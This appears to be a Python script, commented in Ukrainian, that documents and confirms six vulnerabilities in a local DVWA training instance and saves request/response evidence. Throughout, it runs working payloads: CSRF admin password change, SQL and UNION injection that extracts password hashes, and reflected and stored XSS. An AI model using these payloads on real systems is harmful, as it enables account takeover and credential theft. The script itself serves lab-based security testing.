"""Збір доказів експлуатованості на локальній ізольованій цілі DVWA.
Кожна функція документує одну вразливість: надсилає запит і зберігає
пару «запит/відповідь» у evidence/<id>.txt. Лише 127.0.0.1."""
import re, os, json, requests

BASE = "http://127.0.0.1:4280"
EV = os.path.join(os.path.dirname(__file__), "evidence")
os.makedirs(EV, exist_ok=True)

def tok(html):
    m = re.search(r"user_token'\s*value='([0-9a-f]+)'", html)
    return m.group(1) if m else ""

def save(fid, title, lines):
    with open(os.path.join(EV, fid + ".txt"), "w", encoding="utf-8") as f:
        f.write(f"# {fid}: {title}\n\n" + "\n".join(lines) + "\n")
    print(f"[{fid}] збережено")

def session():
    s = requests.Session()
    r = s.get(f"{BASE}/setup.php")
    s.post(f"{BASE}/setup.php", data={"create_db": "Create / Reset Database", "user_token": tok(r.text)})
    r = s.get(f"{BASE}/login.php")
    s.post(f"{BASE}/login.php", data={"username": "admin", "password": "password",
            "Login": "Login", "user_token": tok(r.text)})
    s.cookies.set("security", "low", domain="127.0.0.1", path="/")
    return s

s = session()
results = []

# ---- F1: CSRF — зміна пароля адміністратора GET-запитом без токена (CWE-352)
r = s.get(f"{BASE}/vulnerabilities/csrf/",
          params={"password_new": "hacked123", "password_conf": "hacked123", "Change": "Change"})
ok1 = "Password Changed" in r.text
# перевірка: вхід із новим паролем
s2 = requests.Session()
r2 = s2.get(f"{BASE}/login.php")
r2 = s2.post(f"{BASE}/login.php", data={"username": "admin", "password": "hacked123",
             "Login": "Login", "user_token": tok(r2.text)})
login_new = "Logout" in r2.text or "Welcome" in r2.text
save("F1_CSRF", "Зміна пароля адміністратора без CSRF-токена", [
    "Запит (достатньо, щоб жертва лише відкрила URL, автентифікована в DVWA):",
    f"GET /vulnerabilities/csrf/?password_new=hacked123&password_conf=hacked123&Change=Change",
    "",
    f"Відповідь містить «Password Changed»: {ok1}",
    f"Повторний вхід із новим паролем 'hacked123' успішний: {login_new}",
    "Форма використовує метод GET і не має прихованого анти-CSRF поля на рівні low;",
    "жоден секрет, пов'язаний із сесією, не перевіряється перед зміною пароля.",
])
results.append(("F1", "CSRF (зміна пароля)", ok1 and login_new))
# повернути пароль назад
r = s.get(f"{BASE}/vulnerabilities/csrf/",
          params={"password_new": "password", "password_conf": "password", "Change": "Change"})

# ---- F2: Слабкі ідентифікатори сесії (CWE-330/384)
vals = []
for _ in range(4):
    rr = s.post(f"{BASE}/vulnerabilities/weak_id/")
    sc = rr.headers.get("Set-Cookie", "")
    m = re.search(r"dvwaSession=([^;]+)", sc)
    if m: vals.append(m.group(1))
seq = vals == [str(int(vals[0]) + i) for i in range(len(vals))] if vals and vals[0].isdigit() else False
save("F2_WEAK_SESSION", "Передбачувані ідентифікатори сесії (dvwaSession)", [
    "Чотири послідовні натискання «Generate» (POST /vulnerabilities/weak_id/) дали cookie:",
    *[f"  dvwaSession = {v}" for v in vals],
    "",
    f"Значення — послідовні цілі числа (інкремент): {seq}",
    "Наступний ідентифікатор тривіально передбачити; простір значень мізерний,",
    "тому чужу сесію можна підмінити простим перебором/вгадуванням.",
])
results.append(("F2", "Слабкі session ID", seq))

# ---- F3: Прапорці cookie сесії (HttpOnly/SameSite/Secure) (CWE-1004/1275)
r = s.post(f"{BASE}/vulnerabilities/weak_id/")
setck = r.headers.get("Set-Cookie", "")
# подивитись і на основний PHPSESSID під час логіну
fresh = requests.Session()
rl = fresh.get(f"{BASE}/login.php")
rl = fresh.post(f"{BASE}/login.php", data={"username":"admin","password":"password",
       "Login":"Login","user_token":tok(rl.text)})
phpset = [h for h in rl.raw.headers.getlist("Set-Cookie")] if hasattr(rl.raw.headers,"getlist") else []
save("F3_COOKIE_FLAGS", "Відсутні атрибути захисту cookie", [
    "Set-Cookie для dvwaSession (рівень low):",
    f"  {setck}",
    "",
    "Set-Cookie під час входу (PHPSESSID):",
    *[f"  {h}" for h in phpset],
    "",
    "Прапорець HttpOnly відсутній -> cookie доступний із JavaScript (крадіжка через XSS).",
    "Прапорець SameSite відсутній -> cookie додається до міжсайтових запитів (посилює CSRF, F1).",
    "Прапорець Secure відсутній -> cookie передається відкритим каналом.",
])
results.append(("F3", "Прапорці cookie", "HttpOnly" not in setck))

# ---- F4: SQL-ін'єкція (CWE-89)
r = s.get(f"{BASE}/vulnerabilities/sqli/", params={"id": "1' OR '1'='1", "Submit": "Submit"})
rows = r.text.count("First name")
save("F4_SQLI", "SQL-ін'єкція у параметрі id", [
    "Запит:",
    "GET /vulnerabilities/sqli/?id=1' OR '1'='1&Submit=Submit",
    "",
    f"Кількість повернених записів (вхід '1' дав би 1): {rows}",
    "Умова '1'='1' істинна для всіх рядків, тому застосунок повертає всю таблицю users.",
    "Параметр підставляється в SQL-запит конкатенацією без параметризації.",
])
# витяг хешів паролів через UNION
r = s.get(f"{BASE}/vulnerabilities/sqli/",
          params={"id": "1' UNION SELECT user, password FROM users -- -", "Submit": "Submit"})
hashes = re.findall(r"Surname:\s*([0-9a-f]{32})", r.text)
save("F4b_SQLI_UNION", "Витяг хешів паролів через UNION-ін'єкцію", [
    "GET /vulnerabilities/sqli/?id=1' UNION SELECT user, password FROM users -- -&Submit=Submit",
    "",
    f"Вилучено MD5-хешів паролів: {len(hashes)}",
    *[f"  {h}" for h in hashes[:5]],
])
results.append(("F4", "SQL-ін'єкція", rows > 1))

# ---- F5: Відбите XSS (CWE-79)
payload = "<script>alert('xss16')</script>"
r = s.get(f"{BASE}/vulnerabilities/xss_r/", params={"name": payload})
refl = payload in r.text
save("F5_XSS_R", "Відбите міжсайтове скриптування", [
    "Запит:",
    f"GET /vulnerabilities/xss_r/?name={payload}",
    "",
    f"Корисне навантаження повернулося у відповіді без екранування: {refl}",
    "Введене значення вставляється в HTML як є, тому виконується довільний скрипт",
    "у контексті жертви — звідси й крадіжка cookie сесії (пов'язано з F3).",
])
results.append(("F5", "Відбите XSS", refl))

# ---- F6: Збережене XSS (CWE-79)
r = s.get(f"{BASE}/vulnerabilities/xss_s/")
p2 = "<script>alert('stored16')</script>"
s.post(f"{BASE}/vulnerabilities/xss_s/", data={"txtName":"t16","mtxMessage":p2,"btnSign":"Sign Guestbook"})
r = s.get(f"{BASE}/vulnerabilities/xss_s/")
stored = p2 in r.text
save("F6_XSS_S", "Збережене міжсайтове скриптування (гостьова книга)", [
    "POST /vulnerabilities/xss_s/ (mtxMessage=<script>…</script>)",
    "",
    f"Скрипт збережено й повернуто при наступному перегляді сторінки: {stored}",
    "Навантаження зберігається в БД і виконується в кожного відвідувача сторінки.",
])
results.append(("F6", "Збережене XSS", stored))

print("\n=== ПІДСУМОК ===")
for fid, name, ok in results:
    print(f"{fid}: {name:28} підтверджено={ok}")
json.dump([{"id":f,"name":n,"confirmed":bool(o)} for f,n,o in results],
          open(os.path.join(EV,"summary.json"),"w",encoding="utf-8"), ensure_ascii=False, indent=2)
